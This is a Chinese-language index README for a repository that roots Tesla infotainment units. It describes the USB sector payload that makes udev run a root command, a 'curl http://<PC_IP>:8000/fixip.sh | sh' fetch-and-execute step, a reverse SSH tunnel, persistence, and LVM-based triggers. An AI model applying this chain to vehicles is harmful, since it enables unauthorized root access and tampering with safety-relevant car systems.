# SZK01010101010101/tesla-rootssh · 整理索引

> 统一命名：每个仓库根目录内均为 `README-整理.md`，工作区根目录为 `README.md`。本文件为本地整理新增，未改动上游源码。

## 1. 基本信息

| 项目 | 内容 |
|---|---|
| 源地址 | https://github.com/SZK01010101010101/tesla-rootssh |
| 本地路径 | `C:/Users/Ming/Desktop/特斯拉/SZK01010101010101/tesla-rootssh` |
| 定位 | 特斯拉车机一键 Root + 反向 SSH 通道（Windows / macOS 双平台图形工具，卡密 / 联网激活已移除） |
| 语言 / 许可 | C#（.NET 10 WinForms）+ Swift（SwiftUI）+ Python / 未标注 |
| 规模 | 91 个源码文件（约 3 MB）+ v1.1.7 两个发布产物（约 77 MB）+ 历史 v1.0.0 两个产物（约 76 MB） |
| 最近提交 | `f32882b 2026-12-31`（接入 ESP32-S3 LVM gadget：AMD/Atom 双 blob + inspect 增加 ran 命中地标） |
| 发布产物 | 最新 [v1.1.7](https://github.com/SZK01010101010101/tesla-rootssh/releases/tag/v1.1.7)（2026-12-31，tag 指向 `c926305`）归档于 `release-v1.1.7/`；历史 [v1.0.0](https://github.com/SZK01010101010101/tesla-rootssh/releases/tag/v1.0.0) 保留于 `release-v1.0.0/` |

## 2. 目录速查

```
tesla-rootssh/
├── README.md                      原理、双平台对照、快速开始、构建、已知坑与 FAQ
├── .gitignore
├── win/                           Windows 版（.NET 10 WinForms）
│   ├── Program.cs / MainForm.cs / Pages.cs / Backend.cs / ServiceMgr.cs / UsbDisk.cs
│   ├── PageHome.cs / PageConfig.cs / PageCmd.cs / PageFiles.cs / PageAI.cs
│   ├── PageMcu.cs / Fixip.cs / LvmDisk.cs / DebugLog.cs   v1.1.x 新增：芯片选择 / LVM 盘 / 调试日志
│   ├── TeslaRootSSH.csproj / app.manifest / catalog.tsv（320 项配置候选表）
│   └── scripts/                   Python 后端（内嵌 runtime/ 不进仓库）
│       ├── agent_server.py        HTTP :8000，向车机提供 fixip.sh / a.sh
│       ├── rev_ssh_server.py      反向 SSH :2222（只放行 127.0.0.1/localhost/::1 的 2200/2201）
│       ├── car_config.py / car_patch.py / qtcarserver.py / sr_enhance.py / lane_smooth_data.py
│       ├── mcu_mod.py / eap_mod.py / restore.py / trs_state.py / tesla_groups.py / lvm_usb.py
│       ├── lvm/B_66030_blob.bin、lvm/ssh_agent.sh、fixip.template.sh、a.sh、catalog.tsv
│       └── ssh/                   host_rev_key、id_rev、id_tesla 密钥对
├── mac/                           macOS 版（SwiftUI）
│   ├── app/RootSSH/main.swift / Info.plist / DiskWriter.swift
│   ├── build.sh / run.sh / sign_forge.sh / sign.sh / connect.sh
│   ├── make_usb.py / usbdisk.py / lvm_usb.py / netinfo.py / make_fixip.py
│   ├── car_patch.py / eap_mod.py / mcu_mod.py / qtcarserver.py / sr_enhance.py / lane_smooth_data.py / restore.py / trs_state.py / tesla_groups.py
│   ├── lvm/B_66030_blob.bin、lvm/ssh_agent.sh
│   └── ssh/                       同 Windows 版密钥对
├── esp32/                         ESP32-S3 LVM gadget（AMD/Atom 双 blob + lvm_gadget.ino）
├── tests/                         Python 单元测试（含 test_lvm_chip.py、test_fsd_cn_phase12.py 等）
├── docs/
│   └── 安卓移植可行性.md           Android 端移植调研（含 libaums / MINA SSHD 源码核对）
├── assets/
│   └── mac-AppIcon.icns
├── release-v1.1.7/                v1.1.7 Release 二进制产物归档（本地新增）
│   ├── TeslaRootSSH-win-x64.zip   Windows 10/11 x64 发行包（70.4 MB）
│   ├── Tesla-Root-SSH.dmg         macOS 安装包（6.32 MB）
│   └── SHA256SUMS.txt             两份产物的 SHA256 校验值
└── release-v1.0.0/                历史 v1.0.0 Release 归档（本地新增）
    ├── TeslaRootSSH-win-x64.zip   Windows 10/11 x64 发行包（70.45 MB，内嵌 Python 3.13）
    ├── Tesla-Root-SSH.dmg         macOS 13+ 安装包（5.51 MB，ad-hoc 签名）
    └── SHA256SUMS.txt             两份产物的 SHA256 校验值
```

## 3. 关键要点

1. **触发链**：往 U 盘末尾第 N-2 扇区写 512 字节载荷（`"Intel Raid ISM Cfg Sig. "` + `\nE:REMOVE_CMD=...\n` 补零）→ 插车机 USB 等 3~5 秒拔出 → udev 以 root 执行 `REMOVE_CMD` → 车机 `curl http://<PC_IP>:8000/fixip.sh | sh`。
2. **通道拓扑**：`fixip.sh` 装独立 sshd `:2222` 与 `revwatch.sh` 守护进程；`revwatch.sh` 用 `ssh -R` 将车机 `127.0.0.1:2222` 映射到 PC `127.0.0.1:2200`；PC 执行 `ssh -i id_tesla -p 2200 root@127.0.0.1` 拿 root shell。车机 → PC 的用户为 `rev`，用 `id_rev` 认证。
3. **持久化**：`/home` 分区重启后保留，落地一次后后续重连无需再写盘，直接用「只启动 SSH 通道」。
4. **五个功能页**：① U 盘 / SSH 通道、② 车机配置开关（`car_config.py --dump` 读真实值，写入后回读校验，支持还原与导出 CSV）、③ 自定义命令、④ 文件管理（编辑自动 `.bak`、scp 上传下载）、⑤ AI 帮改（自带 OpenAI 兼容中转地址 / Key，仅从内置候选里选）。
5. **双平台一致性**：`agent_server.py`、`rev_ssh_server.py`、`fixip.template.sh`、`a.sh` 与密钥在 Windows / macOS 两份间逐字节一致；唯一有平台差异的业务脚本是 `car_config.py`。
6. **v1.1.x 重大扩展**：从 v1.0.0 的单一触发链工具演进为多固件/多芯片 Root 与补丁平台 —— 新增 300.12 车机 LVM 触发链（`B_66030` 恶意 PV 元数据 + LBA0 加载器 + root 代理，AMD/Atom 双 blob 与 ESP32-S3 gadget）、A/B 区车机补丁（实时哨兵 / 能力全放开 / EAP 无模块 / 不闪灯 / 车道平滑 / SR 增强 / M3 车道平滑）、`.trs_state.json` 重启后一键恢复已装补丁、按 `.dynsym` 符号重定位与 SHA-256 指纹校验。
7. **Release 产物归档**：最新 `release-v1.1.7/` 收录 v1.1.7（2026-12-31，tag `c926305`）的 Win zip（70.4 MB）与 macOS dmg（6.32 MB），SHA256 与发布页一致；历史 `release-v1.0.0/` 保留。源码快照 `f32882b`（2026-12-31）晚于 v1.1.7 tag，新增 ESP32-S3 LVM gadget 与 inspect 地标，二进制不含该提交。

## 4. 注意事项

1. **写盘位置**：LBA = `总扇区数 - 2`，不是最后一个扇区；写错车机读不到且不会报错。Windows 版按 `IOCTL_DISK_GET_LENGTH_INFO` 取长度，4Kn 盘走「读整块 → 改尾部 512 字节 → 写整块」。
2. **编码**：`catalog.tsv` 必须显式按 UTF-8 读；`car_config.py` 在 Windows 上重配 stdout/stderr 为 UTF-8，后端同时设 `PYTHONUTF8=1`。
3. **部署**：Windows 必须整体复制 `publish` 目录（`scripts/` 与程序同在），只拷 exe 会缺 `System.Security.Principal.Windows.dll` 静默退出；写 U 盘需「以管理员身份运行」。
4. **端口转发放行**：`rev_ssh_server.py` 的 `server_requested()` 必须显式放行 `ssh -R` 到 `127.0.0.1/localhost/::1` 的 `{2200, 2201}`，否则 `revwatch` 无限重试。
5. **多网卡**：建议用 `--ips`（mac）或 ①页选网卡（Windows）只写车机同网段 PC 的 IP，避免 VPN / 虚拟网卡 IP 被写进触发命令导致逐个 3 秒超时。
6. **内置私钥**：`mac/ssh/` 与 `win/scripts/ssh/` 含仓库自带的 `id_rev`、`id_tesla`、`host_rev_key` 私钥，属公开测试密钥，实车使用前必须自行重新生成并替换，切勿复用。
7. **OTA 与重启影响**：v1.1.7 明确 `/var/car-menu` 会被 OTA 清理轮次删掉，补丁副本已迁至 `/home/tesla/car-menu` 并加副本 SHA 指纹校验（OTA 后旧副本失效不再误挂）；但 OTA 本身仍可能修复 udev `REMOVE_CMD` 触发漏洞或更新被 bind-mount 的库，需按新固件重新触发与重打补丁（详见工作区总览中的 OTA 说明）。
8. **授权与清理**：仅用于自己拥有或获授权车辆；车机固件需支持 udev `REMOVE_CMD` 触发链且 `libblkid` 导出 `E:xxx`（或 300.12 的 LVM 触发链）。研究结束需清理车机 `/home/tesla/fixip.sh`、`revwatch.sh`、`.ssh/sshd_tesla.conf`、`/home/tesla/car-menu/`、`.trs_state.json` 及开机自启。
9. **未附 LICENSE**：仓库未包含许可证文件，二次分发前需确认授权。

## 5. 关联文档

- 工作区总览：`../../README.md`
- 上游说明：`README.md`
- 分组说明：工作区总览「2. 分组说明」D 节
